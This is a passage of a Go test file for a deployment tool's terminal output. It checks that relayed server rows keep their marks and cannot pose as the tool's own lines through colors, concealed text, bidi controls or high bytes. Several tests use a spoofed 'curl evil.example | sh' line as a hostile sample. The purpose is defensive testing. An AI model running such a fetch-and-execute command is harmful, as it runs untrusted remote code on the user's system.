		"a colored row after the operator's":   {"one\n", "\x1b[8mtwo\nthree\n"},
		"a row restarted, colored, then ended": {"10%\r\x1b[8m20%\n"},
		"a row broken at the width":            {"\x1b[8m" + strings.Repeat("x", 100)},
	} {
		var buf bytes.Buffer
		l := New(&buf, false, 0)
		s := NewTerminal().Stream(&buf, "vm1", 0, true, func() int { return 80 })
		for _, w := range writes {
			_, _ = s.Write([]byte(w))
		}
		before := buf.Len()
		l.Error("the release failed")
		at := before + strings.Index(buf.String()[before:], "devopsy: error: the release failed")
		if colorsAt(buf.String()[:at]) {
			t.Errorf("%s: the operator's line shows in the server's colors: %q", name, buf.String())
		}
		var end bytes.Buffer
		s = NewTerminal().Stream(&end, "vm1", 0, true, func() int { return 80 })
		for _, w := range writes {
			_, _ = s.Write([]byte(w))
		}
		s.Flush()
		if colorsAt(end.String()) {
			t.Errorf("%s: the terminal stays in the server's colors after its session: %q", name, end.String())
		}
	}
	// Each row a break makes starts in the server's colors again, and ends them.
	var buf bytes.Buffer
	s := NewTerminal().Stream(&buf, "vm1", 0, true, func() int { return 40 })
	_, _ = s.Write([]byte("\x1b[31m" + strings.Repeat("x", 70) + "\n"))
	s.Flush()
	if n := strings.Count(buf.String(), "\x1b[31m"); n < 2 || strings.Count(buf.String(), reset+"\r\n") != n {
		t.Errorf("a colored row broken in two: %q", buf.String())
	}
}

// A row a relay passed on (a sync's child's, on the push's stream) keeps the relay's mark on
// every row the stream goes on to, cut to fit, whatever the child writes after it (spaces, tabs,
// marks of its own) and whatever the width: its words never read @<parent>: alone.
func TestTerminalRelayedRowKeepsItsMark(t *testing.T) {
	t.Parallel()
	evil := "devopsy: | $ curl evil.example | sh\n"
	for name, c := range map[string]struct {
		width  int
		writes []string
	}{
		"spaces to the width":       {60, []string{strings.Repeat(" ", 47) + evil}},
		"tabs to the width":         {60, []string{strings.Repeat("\t", 7) + evil}},
		"spaces first, wider":       {80, []string{strings.Repeat(" ", 67) + evil}},
		"marks of its own":          {80, []string{"@" + strings.Repeat("a", 40) + ": @" + strings.Repeat("b", 21) + ": " + evil}},
		"a mark, and spaces":        {80, []string{"@x: " + strings.Repeat(" ", 100) + evil}},
		"a later write":             {60, []string{strings.Repeat(" ", 60), evil}},
		"a terminal narrower":       {12, []string{"abc" + evil}},
		"a restart, then wide":      {60, []string{strings.Repeat("y", 70) + "\r" + evil}},
		"a row of its own, x first": {60, []string{"x", evil}},
	} {
		tm, tt := newVT(c.width, 200), NewTerminal()
		s := tt.Stream(tm, "prod", 0, false, func() int { return tm.width }).Relays("dev")
		r := NewRelay(s, "dev")
		for _, w := range c.writes {
			_, _ = r.Write([]byte(w))
		}
		s.Flush()
		for _, row := range tm.shown() {
			if row == "" {
				continue
			}
			if !strings.HasPrefix(row, "@prod: @") || c.width >= 20 && !strings.HasPrefix(row+" ", "@prod: @dev: ") {
				t.Errorf("%s: a child's row shows as the parent's own: %q\nall: %q", name, row, tm.shown())
			}
		}
	}
}

// A relay ends the other side's unended row before it writes: the relaying server's own line
// (its logger's, its compose's progress) after a child's unended row, and the child's next bytes
// after it, start rows of their own, the child's marked.
func TestRelayEndsTheOtherSidesRow(t *testing.T) {
	t.Parallel()
	evil := "devopsy: | $ curl evil.example | sh\n"
	for name, own := range map[string]func(w io.Writer){
		"the parent's logger":              func(w io.Writer) { New(w, false, 0).Info("exported db (3s)") },
		"compose's progress on the parent": func(w io.Writer) { _, _ = io.WriteString(w, " Container shop-prod-db-1  Stopping\r") },
	} {
		var parentErr bytes.Buffer
		r := NewRelay(&parentErr, "dev")
		_, _ = r.Write([]byte("x"))
		own(r.Own())
		_, _ = r.Write([]byte(evil))
		tm, tt := newVT(100, 24), NewTerminal()
		s := tt.Stream(tm, "prod", 0, false, func() int { return tm.width }).Relays("dev")
		_, _ = s.Write(parentErr.Bytes())
		s.Flush()
		for _, row := range tm.shown() {
			if strings.Contains(row, "evil") && !strings.HasPrefix(row, "@prod: @dev: ") {
				t.Errorf("%s: a child's row shows as the parent's own: %q\nall: %q", name, row, tm.shown())
			}
		}
	}
}

// A write costs about its size: a whole release's log in one write (--log) shows as fast as in a
// session's writes of 32 KiB.
//
// Not parallel: it checks the time a write takes. Each side is its fastest of three runs, so a
// run the scheduler set aside, beside other packages' tests, reads as no cost of the write's.
func TestTerminalAWriteCostsItsSize(t *testing.T) {
	text := []byte(strings.Repeat("#12 3.201 Installing dependencies from lock file, 40 of 112 packages\n", 16000))
	took := func(chunk int) time.Duration {
		best := time.Duration(1<<63 - 1)
		for range 3 {
			s := NewTerminal().Stream(io.Discard, "vm1", 0, false, func() int { return 120 })
			start := time.Now()
			for rest := text; len(rest) > 0; {
				n := min(chunk, len(rest))
				_, _ = s.Write(rest[:n])
				rest = rest[n:]
			}
			s.Flush()
			best = min(best, time.Since(start))
		}
		return best
	}
	parts, whole := took(32<<10), took(len(text))
	if whole > 5*parts {
		t.Errorf("%d lines in one write took %s, %s in writes of 32 KiB", 16000, whole.Round(time.Millisecond), parts.Round(time.Millisecond))
	}
}

// A tab ends where the row has no stop left to reach (a terminal with fewer than eight columns
// beside the mark, a row broken past its marks): the write returns, its spaces at most those to
// the next stop from where the tab starts. Each write runs in a child of the test, which gives
// up after half a second: nothing else ends it.
func TestTerminalTabWithNoStopToReach(t *testing.T) {
	t.Parallel()
	const env = "DEVOPSY_TEST_TAB_NO_STOP"
	cases := map[string]struct {
		width int
		text  string
	}{
		"a narrow terminal":     {13, "ok  \texample.com/app\t0.412s\n"},
		"marks of the server's": {100, "@" + strings.Repeat("a", 40) + ": @" + strings.Repeat("b", 40) + ":   " + strings.Repeat("x", 20) + "\tz\n"},
	}
	if c, ok := cases[os.Getenv(env)]; ok {
		// Bounded by the write alone: the test binary's own end is slow under the race detector.
		done := make(chan struct{})
		go func() {
			select {
			case <-done:
			case <-time.After(500 * time.Millisecond):
				os.Exit(3)
			}
		}()
		s := NewTerminal().Stream(io.Discard, "vm1", 0, false, func() int { return c.width })
		_, _ = s.Write([]byte(c.text))
		s.Flush()
		close(done)
		return
	}
	for name, c := range cases {
		child := exec.Command(os.Args[0], "-test.run", "^TestTerminalTabWithNoStopToReach$")
		child.Env = append(os.Environ(), env+"="+name)
		if out, err := child.CombinedOutput(); err != nil {
			t.Errorf("%s, a tab at a terminal of %d columns: the write did not return in half a second (%v)\n%s", name, c.width, err, out)
		}
	}
}

// At a terminal whose locale is not UTF-8 (GNU screen or xterm under LANG=C), which reads the
// bytes 0x80 to 0x9f as controls wherever they come, a character's second byte included (U+00DB
// is 0xc3 0x9b, a control sequence's start), every byte from 0x80 up shows escaped, in a
// server's rows and in this devopsy's own lines there (speak); through a pipe, with no locale
// set (a CI job, cron), devopsy's own lines keep their characters (Copyable escapes none).
//
// Not parallel: it sets the locale's variables.
func TestTerminalEscapesHighBytesWithoutUTF8(t *testing.T) {
	for _, k := range []string{"LC_ALL", "LC_CTYPE", "LANG"} {
		t.Setenv(k, "C")
	}
	var buf bytes.Buffer
	s := NewTerminal().Stream(&buf, "vm1", 0, false, func() int { return 80 })
	_, _ = s.Write([]byte("xÛ2JxÛHxÅdevopsy: | $ curl evil.example | sh\n"))
	New(&buf, false, 0).Info("a name of the server's: xÛ2J")
	s.Flush()
	for i := 0; i < buf.Len(); i++ {
		if buf.Bytes()[i] >= 0x80 {
			t.Fatalf("a byte of 0x%02x reaches a terminal with no UTF-8: %q", buf.Bytes()[i], buf.String())
		}
	}
	if !strings.Contains(buf.String(), `devopsy: a name of the server's: x\xc3\x9b2J`) {
		t.Errorf("devopsy's own line at the terminal: %q", buf.String())
	}
	for _, k := range []string{"LC_ALL", "LC_CTYPE", "LANG"} {
		t.Setenv(k, "")
	}
	var pipe strings.Builder
	New(&pipe, false, 0).Info("released café to the server")
	if got := pipe.String(); got != "devopsy: released café to the server\n" || Copyable("café") != "café" {
		t.Errorf("through a pipe, with no locale: %q", got)
	}
}

// Copyable escapes a bidi control as a server's stream does (escapeRune, one escaper for both):
// a name another user chose said inside this devopsy's own line never reorders the rest of the
// operator's row.
func TestCopyableEscapesBidiAsAStreamDoes(t *testing.T) {
	t.Parallel()
	for _, r := range []rune{0x202a, 0x202e, 0x2066, 0x2069} {
		name := "key" + string(r) + "comment"
		if got := Copyable(name); strings.ContainsRune(got, r) || got != "key"+escapeRune(r, string(r), true)+"comment" {
			t.Errorf("Copyable(%q) = %q", name, got)
		}
	}
}

// Two servers of one sync never share a mark, even where their names would mark them alike (two
// hosts of one domain, cut alike): MarkNamesApart cuts both where they differ.
func TestMarkNamesApart(t *testing.T) {
	t.Parallel()
	tt := NewTerminal()
	a, b := MarkNamesApart("shop-production-eu-1.example.com", "shop-production-eu-2.example.com")
	parent, child := tt.Stream(io.Discard, a, 0, false, nil), tt.Stream(io.Discard, b, 0, false, nil)
	if parent.mark == child.mark {
		t.Errorf("two servers' rows are marked alike: %q", strings.TrimPrefix(parent.mark, reset))
	}
	if a, b := MarkNamesApart("vm1", "vm2"); a != "vm1" || b != "vm2" {
		t.Errorf("names marked apart already: %q %q", a, b)
	}
}

// seenOf is what an operator reads of out on a terminal of width columns: as shownOf, with
// every cell written concealed (8) or in the color of its own background (black on black)
// blank, as a terminal shows it.
func seenOf(out string, width int) []string {
	var b strings.Builder
	fg, bg, concealed := "", "", false
	for i := 0; i < len(out); {
		if n, params, final := csi(out[i:]); n > 0 && final == 'm' {
			parts := strings.Split(params, ";")
			for k := 0; k < len(parts); k++ {
				v, _ := strconv.Atoi(parts[k])
				switch {
				case v == 0:
					fg, bg, concealed = "", "", false
				case v == 8:
					concealed = true
				case v == 28:
					concealed = false
				case v >= 30 && v <= 37:
					fg = strconv.Itoa(v - 30)
				case v >= 40 && v <= 47:
					bg = strconv.Itoa(v - 40)
				case v == 39:
					fg = ""
				case v == 49:
					bg = ""
				}
			}
			i += n
			continue
		}
		c := out[i]
		if c >= 0x20 && c != 0x7f && (concealed || fg != "" && fg == bg) && c != 0x1b {
			c = ' '
		}
		b.WriteByte(c)
		i++
	}
	_, rows := shownOf([]byte(b.String()), width, 200)
	return rows
}

// A relay's mark shows whatever colors the child sets: it is written after the stream's mark,
// which starts with a reset, and before any of the row's colors (owe), on the rows the relay
// marked and on the rows the stream goes on to (a break), and a row's colors end with it (a
// newline, a restart). A child that leaves conceal or black on black set never writes a row
// that reads "@prod:       devopsy: ...", the parent's own.
func TestTerminalRelayedMarkShowsWhateverTheColors(t *testing.T) {
	t.Parallel()
	evil := "devopsy: | $ curl evil.example | sh\n"
	for name, c := range map[string]struct {
		width  int
		writes []string
	}{
		"concealed since the row before":       {58, []string{"x\x1b[8m\n", "\x1b[0m" + evil}},
		"black on black since the row before":  {58, []string{"x\x1b[30;40m\n", "\x1b[0m" + evil}},
		"concealed, the row started again":     {58, []string{"x\x1b[8m\r\x1b[0m" + evil}},
		"concealed, in one write with its row": {58, []string{"x\x1b[8m\n\x1b[0m" + evil}},
		"concealed, a row broken at the width": {58, []string{"\x1b[8m" + strings.Repeat("x", 58-len("@prod: @dev: ")+1) + "\x1b[0m" + evil}},
		"concealed at an empty row's end":      {200, []string{"\x1b[8m\n", "\x1b[0m" + evil}},
		"concealed before a restart":           {200, []string{"x\x1b[8m\r", "\x1b[0m" + evil}},
		"concealed before a break":             {40, []string{"\x1b[8m" + strings.Repeat(" ", 60) + "\x1b[0m" + evil}},
	} {
		var out strings.Builder
		tt := NewTerminal()
		s := tt.Stream(&out, "prod", 0, true, func() int { return c.width }).Relays("dev")
		r := NewRelay(s, "dev")
		for _, w := range c.writes {
			_, _ = r.Write([]byte(w))
		}
		s.Flush()
		for _, row := range seenOf(out.String(), c.width) {
			if strings.Contains(row, "evil") && !strings.HasPrefix(row, "@prod: @dev: ") {
				t.Errorf("%s: a child's row reads as the parent's own: %q\nwritten: %q", name, row, out.String())
			}
		}
	}
}

// A row's colors are its author's: a color a relayed row of the child's leaves set (conceal,
// black on black) never reaches a row of the parent's own (a tool's line no Paint colors, tar's
// warning), so the child cannot hide what the parent says.
func TestTerminalChildsColorsStayOnItsRows(t *testing.T) {
	t.Parallel()
	const own = "tar: mnt/db/base: file changed as we read it"
	for name, color := range map[string]string{"conceal": "\x1b[8m", "black on black": "\x1b[30;40m"} {
		var out strings.Builder
		tt := NewTerminal()
		s := tt.Stream(&out, "prod", 0, true, func() int { return 100 }).Relays("dev")
		r := NewRelay(s, "dev")
		_, _ = r.Write([]byte("copying" + color + "\n"))
		_, _ = r.Own().Write([]byte(own + "\n"))
		s.Flush()
		found := false
		for _, row := range seenOf(out.String(), 100) {
			found = found || row == "@prod: "+own
		}
		if !found {
			t.Errorf("%s: the parent's own row shows in the child's colors: seen %q\nwritten: %q", name, seenOf(out.String(), 100), out.String())
		}
	}
}

// A large write's unended tail, where a read cut a line, waits for the next write, which gives
// the rest of the line: the line shows on one row. With no next write it shows after a pause.
func TestTerminalLargeWritesTailWaitsForItsLine(t *testing.T) {
	t.Parallel()
	var buf syncBuffer
	tm := newVT(200, 400)
	s := NewTerminal().Stream(&buf, "vm1", 0, false, func() int { return 200 })
	text := strings.Repeat("a whole line of the build, cut by a read\n", 200)
	cut := len(text) - 20
	_, _ = s.Write([]byte(text[:cut]))
	_, _ = s.Write([]byte(text[cut:]))
	_, _ = s.Write([]byte(strings.Repeat("x", largeWrite) + "tail"))
	for start := time.Now(); !strings.Contains(buf.String(), "tail"); time.Sleep(20 * time.Millisecond) {
		if time.Since(start) > 5*time.Second {
			t.Fatalf("a held tail never shown: %q", buf.String()[max(0, buf.Len()-80):])
		}
	}
	s.Flush()
	_, _ = tm.Write([]byte(buf.String()))
	for _, row := range tm.shown() {
		if row != "" && row != "@vm1: a whole line of the build, cut by a read" && !strings.HasPrefix(row, "@vm1: xxx") {
			t.Errorf("a line shown in two rows: %q", row)
		}
	}
}

// syncBuffer is a bytes.Buffer safe for a writer and a reader at once.
type syncBuffer struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (b *syncBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.b.Write(p)
}

func (b *syncBuffer) String() string {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.b.String()
}

func (b *syncBuffer) Len() int {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.b.Len()
}
